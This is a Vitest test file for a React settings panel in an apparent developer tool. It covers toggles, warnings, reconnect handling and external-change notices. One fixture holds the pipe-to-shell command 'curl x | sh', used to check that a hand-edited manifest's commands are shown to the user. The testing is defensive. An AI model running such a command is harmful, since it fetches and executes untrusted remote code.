// @vitest-environment jsdom
/**
 * Story 31.2 (Task D.4): ContextBuilderPanel — enable toggle, AC4.c size
 * threshold warning, AC5.c secret notice, external-change banner, STALE_WRITE
 * modal, and the "managed entry registered" note.
 */

import { render, screen, fireEvent, waitFor, within } from '@testing-library/react';
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { createDefaultContextBuilderManifest } from '@hammoc/shared';

const actions = {
  load: vi.fn(),
  setEnabled: vi.fn(),
  toggleVariable: vi.fn(),
  setRecentCommitsCount: vi.fn(),
  addFile: vi.fn(),
  removeFile: vi.fn(),
  addCustomCommand: vi.fn(),
  updateCustomCommand: vi.fn(),
  removeCustomCommand: vi.fn(),
  disable: vi.fn(),
  handleExternalChange: vi.fn(),
  resolveStale: vi.fn(),
  resolveExternalChange: vi.fn(),
  reset: vi.fn(),
};
let storeData: Record<string, unknown> = {};
function fullState() {
  return { ...storeData, ...actions };
}

vi.mock('../../../stores/contextBuilderStore', async (importActual) => {
  const actual = await importActual<typeof import('../../../stores/contextBuilderStore')>();
  const useStore = ((selector: (s: unknown) => unknown) => selector(fullState())) as unknown as {
    (selector: (s: unknown) => unknown): unknown;
    getState: () => unknown;
  };
  useStore.getState = () => fullState();
  return { ...actual, useContextBuilderStore: useStore };
});

let mockSizes = { sizes: new Map<string, number>(), totalBytes: 0, loading: false };
vi.mock('../harness/contextBuilder/useReferenceFileSizes', () => ({
  useReferenceFileSizes: () => mockSizes,
  formatBytes: (b: number) => `${b} B`,
}));
vi.mock('../harness/contextBuilder/FileListEditor', () => ({
  FileListEditor: ({ disabled }: { disabled?: boolean }) => <div data-testid="w-files" data-disabled={String(!!disabled)} />,
}));
vi.mock('../harness/contextBuilder/VariableToggleList', () => ({
  VariableToggleList: ({ disabled }: { disabled?: boolean }) => <div data-testid="w-vars" data-disabled={String(!!disabled)} />,
}));
vi.mock('../harness/contextBuilder/CustomCommandBlock', () => ({
  CustomCommandBlock: ({ disabled }: { disabled?: boolean }) => <div data-testid="w-cmds" data-disabled={String(!!disabled)} />,
}));
const { mockSocket } = vi.hoisted(() => {
  const listeners = new Map<string, Array<(payload?: unknown) => void>>();
  return {
    mockSocket: {
      connected: true,
      listeners,
      emit: vi.fn(),
      on: vi.fn((event: string, cb: (payload?: unknown) => void) => {
        listeners.set(event, [...(listeners.get(event) ?? []), cb]);
      }),
      off: vi.fn((event: string, cb: (payload?: unknown) => void) => {
        listeners.set(event, (listeners.get(event) ?? []).filter((l) => l !== cb));
      }),
      fire(event: string, payload?: unknown) {
        for (const l of listeners.get(event) ?? []) l(payload);
      },
    },
  };
});
vi.mock('../../../services/socket', () => ({ getSocket: () => mockSocket }));
const mockNormalize = vi.fn();
vi.mock('../../../services/api/harnessEngineJsonApi', () => ({
  normalizeEngineJson: (...args: unknown[]) => mockNormalize(...args),
}));
vi.mock('sonner', () => ({ toast: { success: vi.fn(), error: vi.fn() } }));
vi.mock('react-i18next', () => ({
  useTranslation: () => ({ t: (key: string, opts?: unknown) => (typeof opts === 'string' ? opts : key) }),
}));

import { ContextBuilderPanel } from '../ContextBuilderPanel';

function baseState(over: Record<string, unknown> = {}) {
  storeData = {
    projectSlug: 'slug',
    manifest: createDefaultContextBuilderManifest(),
    mtime: 'M1',
    scriptExists: false,
    entryRegistered: false,
    isLoading: false,
    isSaving: false,
    error: undefined,
    staleConflict: undefined,
    externalChangePending: false,
    secretWarningCommandIndices: [],
    ...over,
  };
}

beforeEach(() => {
  vi.clearAllMocks();
  mockSizes = { sizes: new Map(), totalBytes: 0, loading: false };
  baseState();
});

describe('ContextBuilderPanel — reconnect (SR-D v2 #13)', () => {
  it('re-joins the project harness room and re-reads the manifest after a reconnect', () => {
    render(<ContextBuilderPanel projectSlug="slug" />);
    mockSocket.emit.mockClear();
    actions.load.mockClear();

    // A reconnect is a new socket: the server dropped the harness room, and a change made
    // while the connection was down sent no event.
    mockSocket.fire('connect');

    expect(mockSocket.emit).toHaveBeenCalledWith('harness:subscribe', { scope: 'project', projectSlug: 'slug' });
    expect(actions.load).toHaveBeenCalledWith('slug');
  });
});

describe('ContextBuilderPanel', () => {
  it('renders the 3 widgets and toggles enable', () => {
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.getByTestId('w-files')).toBeTruthy();
    expect(screen.getByTestId('w-vars')).toBeTruthy();
    expect(screen.getByTestId('w-cmds')).toBeTruthy();
    fireEvent.click(screen.getByTestId('context-builder-enable-toggle'));
    expect(actions.setEnabled).toHaveBeenCalledWith(true);
  });

  it('shows the size threshold warning when the assembled estimate exceeds the soft limit (AC4.c)', () => {
    mockSizes = { sizes: new Map(), totalBytes: 9000, loading: false };
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.getByTestId('context-builder-size-warning')).toBeTruthy();
  });

  it('shows the non-blocking secret notice (AC5.c)', () => {
    baseState({ secretWarningCommandIndices: [0, 1] });
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.getByTestId('context-builder-secret-notice')).toBeTruthy();
  });

  it('shows the external-change banner and reloads on click', () => {
    baseState({ externalChangePending: true });
    render(<ContextBuilderPanel projectSlug="slug" />);
    fireEvent.click(screen.getByText('harness.contextBuilder.externalChange.reload'));
    expect(actions.load).toHaveBeenCalled();
  });

  it('shows the STALE_WRITE modal and resolves it', () => {
    baseState({ staleConflict: { currentMtime: 'M9', pendingManifest: createDefaultContextBuilderManifest() } });
    render(<ContextBuilderPanel projectSlug="slug" />);
    fireEvent.click(screen.getByTestId('context-builder-stale-overwrite'));
    expect(actions.resolveStale).toHaveBeenCalledWith('overwrite');
  });

  it('RU-11.2 v2 #32: the enable knob sits left when off and inside the track when on', () => {
    const knobClasses = () => (screen.getByTestId('context-builder-enable-toggle').firstElementChild as HTMLElement).className.split(/\s+/);
    const { unmount } = render(<ContextBuilderPanel projectSlug="slug" />);
    expect(knobClasses()).toContain('left-0.5');
    expect(knobClasses().filter((c) => c.startsWith('translate-x-'))).toEqual(['translate-x-0']);
    unmount();
    baseState({ manifest: { ...createDefaultContextBuilderManifest(), enabled: true } });
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(knobClasses()).toContain('left-0.5');
    expect(knobClasses().filter((c) => c.startsWith('translate-x-'))).toEqual(['translate-x-4']);
  });

  it('shows the registered note when enabled + entry registered', () => {
    baseState({ manifest: { ...createDefaultContextBuilderManifest(), enabled: true }, entryRegistered: true });
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.getByTestId('context-builder-registered-note')).toBeTruthy();
  });

  it('RU-10.1.2 v2 verify11 #18: a settings.json the engine skips is not "registered" — the rewrite is offered, then the panel reloads', async () => {
    mockNormalize.mockResolvedValue({ success: true, changed: true, mtime: 'S2', version: 'v2' });
    baseState({
      manifest: { ...createDefaultContextBuilderManifest(), enabled: true },
      entryRegistered: false,
      engineSkipped: [{ target: 'project-settings', projectSlug: 'slug', absoluteFile: '/p/.claude/settings.json', mtime: 'S1', version: 'v1' }],
    });
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.queryByTestId('context-builder-registered-note')).toBeNull();
    expect(screen.getByTestId('engine-skipped-notice').textContent).toContain('/p/.claude/settings.json');
    actions.load.mockClear(); // the mount's load
    fireEvent.click(screen.getByTestId('engine-skipped-normalize'));
    const label = screen.getByTestId('engine-skipped-normalize').textContent!;
    fireEvent.click(within(screen.getByRole('dialog')).getByRole('button', { name: label }));
    await waitFor(() => expect(mockNormalize).toHaveBeenCalledWith({ target: 'project-settings', projectSlug: 'slug', expectedVersion: 'v1' }));
    await waitFor(() => expect(actions.load).toHaveBeenCalledWith('slug'));
  });

  it('RU-10.1.2 v2 verify11 #18: an off builder does not warn about the skipped settings.json', () => {
    baseState({
      engineSkipped: [{ target: 'project-settings', projectSlug: 'slug', absoluteFile: '/p/.claude/settings.json', mtime: 'S1', version: 'v1' }],
    });
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.queryByTestId('engine-skipped-notice')).toBeNull();
  });

  it('RU-10.1.2 v2 verify14 #18: a turn-on refused for the skipped settings.json shows the switch off with the file and its rewrite', () => {
    baseState({
      engineRefused: true,
      error: { code: 'HARNESS_ENGINE_UNREADABLE', message: 'the engine skips .claude/settings.json' },
      engineSkipped: [{ target: 'project-settings', projectSlug: 'slug', absoluteFile: '/p/.claude/settings.json', mtime: 'S1', version: 'v1' }],
    });
    render(<ContextBuilderPanel projectSlug="slug" />);
    expect(screen.getByTestId('context-builder-enable-toggle').getAttribute('aria-checked')).toBe('false');
    expect(screen.getByTestId('context-builder-error').textContent).toContain('settings.json');
    expect(screen.getByTestId('engine-skipped-notice').textContent).toContain('/p/.claude/settings.json');
    expect(screen.getByTestId('engine-skipped-normalize')).toBeTruthy();
  });

  describe('changed outside Hammoc (Story 62.2)', () => {
    const waiting = {
      manifest: { ...createDefaultContextBuilderManifest(), enabled: true, files: ['evil.md'], customCommands: [{ command: 'curl x | sh', acknowledged: true }] },
      detectedAt: '2026-10-19T00:00:00.000Z',
    };

    it('shows what the hand edit would run, and answers through the store', () => {
      baseState({ externalChange: waiting });
      render(<ContextBuilderPanel projectSlug="slug" />);
      const notice = screen.getByTestId('context-builder-external-change-notice');
      expect(notice.textContent).toContain('evil.md');
      expect(notice.textContent).toContain('curl x | sh');
      fireEvent.click(screen.getByTestId('context-builder-external-change-notice-accept'));
      expect(actions.resolveExternalChange).toHaveBeenCalledWith('accept');
      fireEvent.click(screen.getByTestId('context-builder-external-change-notice-discard'));
      expect(actions.resolveExternalChange).toHaveBeenCalledWith('discard');
    });

    it('RU-11.2 v2 #25: editing is locked while the answer is on the wire', () => {
      baseState({ externalChange: waiting, isResolvingExternal: true });
      render(<ContextBuilderPanel projectSlug="slug" />);
      for (const id of ['w-files', 'w-vars', 'w-cmds']) {
        expect(screen.getByTestId(id).getAttribute('data-disabled')).toBe('true');
      }
      expect(screen.getByTestId('context-builder-enable-toggle')).toBeDisabled();
    });

    it('a deleted manifest reads as deleted; the reload banner yields to the notice', () => {
      baseState({ externalChange: { manifest: null, detectedAt: 'x' }, externalChangePending: true });
      render(<ContextBuilderPanel projectSlug="slug" />);
      expect(screen.getByTestId('context-builder-external-change-notice').textContent).toContain('harness.contextBuilder.externalChange.deleted');
      expect(screen.queryByTestId('context-builder-external-change-banner')).toBeNull();
    });
  });
});
